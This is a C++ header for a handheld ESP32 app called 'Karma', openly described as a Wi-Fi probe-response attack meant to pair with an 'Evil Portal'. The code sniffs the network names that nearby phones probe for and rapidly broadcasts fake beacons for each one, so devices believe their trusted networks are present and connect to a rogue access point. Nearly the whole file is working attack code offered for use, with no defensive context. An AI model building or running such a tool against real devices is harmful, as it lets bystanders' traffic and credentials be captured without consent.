// =============================================================================
//  KarmaApp.h  -  "Karma" probe-response attack.
//     Listens for the SSIDs that nearby phones are actively probing for, then
//     beacons those exact SSIDs back so the devices believe their preferred
//     networks are in range. Pairs well with Evil Portal.
// =============================================================================
#pragma once
#include "core/App.h"
#include "ui/UI.h"
#include "WifiCommon.h"
#include <esp_random.h>
extern "C" {
  #include "esp_wifi.h"
}

class KarmaApp : public App {
public:
    KarmaApp() { title = "Karma"; _self = this; }

    void onEnter() override {
        _n = 0; _sent = 0; _beat = 0; _sel = 0;
        esp_fill_random(_mac, 6);
        _mac[0] = (_mac[0] & 0xFE) | 0x02;      // locally-administered, unicast
        WifiCtl::beginRaw(1);
        esp_wifi_set_promiscuous_rx_cb(&cb);
        markDirty();
    }
    void onExit() override {
        esp_wifi_set_promiscuous_rx_cb(nullptr);
        WifiCtl::stop();
    }

    App* tick(Btn b) override {
        if (b == Btn::Back) return BACK;
        if (b == Btn::Next && _n) { _sel = (_sel + 1) % _n; markDirty(); }
        if (b == Btn::Select || b == Btn::Alt) { _on = !_on; markDirty(); }

        if (_on && _n) {                         // beacon all captured SSIDs fast
            uint8_t buf[128];
            for (int i = 0; i < _n; ++i) {
                _mac[5] = (uint8_t)i;            // unique BSSID per fake SSID
                int len = WifiCtl::buildBeacon(buf, _ssid[i], _mac, 1);
                WifiCtl::send(buf, len);
                _sent++;
            }
        }
        uint32_t now = millis();
        if (now - _beat >= 500) { _beat = now; markDirty(); }
        return nullptr;
    }

    void draw() override {
        const Palette& p = theme();
        char hdr[28]; snprintf(hdr, sizeof(hdr), "Karma (%d)", _n);
        UI::header(hdr);
        if (_n == 0) {
            M5.Display.fillRect(0, UI::bodyTop(), SCREEN_W, UI::bodyHeight(), p.bg);
            M5.Display.setFont(&fonts::Font0);
            M5.Display.setTextDatum(middle_center);
            M5.Display.setTextColor(p.textDim, p.bg);
            M5.Display.setTextSize(1);
            M5.Display.drawString("listening for probes...",
                                  SCREEN_W/2, UI::bodyTop()+24);
            M5.Display.drawString("walk near some phones",
                                  SCREEN_W/2, UI::bodyTop()+42);
        } else {
            UI::list(_n, _sel, [this](int i){
                static char r[40];
                snprintf(r, sizeof(r), "%s", _ssid[i]);
                return (const char*)r;
            });
        }
        char foot[20];
        snprintf(foot, sizeof(foot), _on ? "Stop" : "Reply");
        UI::footer(_n ? "Scroll" : "-", foot, "Back");
    }

private:
    static constexpr int MAXS = 32;

    static void cb(void* buf, wifi_promiscuous_pkt_type_t type) {
        if (!_self) return;
        auto* pkt = (wifi_promiscuous_pkt_t*)buf;
        const uint8_t* pl = pkt->payload;
        if (pl[0] != 0x40) return;               // probe request only
        // SSID element starts at offset 24 (tag 0x00, len, ssid...)
        if (pl[24] != 0x00) return;
        int len = pl[25];
        if (len <= 0 || len > 32) return;         // skip wildcard/invalid
        char s[33];
        memcpy(s, pl + 26, len); s[len] = 0;
        for (int i = 0; i < len; ++i)             // printable only
            if (s[i] < 32 || s[i] > 126) return;
        for (int i = 0; i < _self->_n; ++i)
            if (strcmp(_self->_ssid[i], s) == 0) return;
        if (_self->_n < MAXS) strcpy(_self->_ssid[_self->_n++], s);
    }

    inline static KarmaApp* _self = nullptr;
    char _ssid[MAXS][33];
    uint8_t _mac[6];
    volatile int _n = 0;
    int _sel = 0;
    bool _on = true;
    uint32_t _sent = 0, _beat = 0;
};
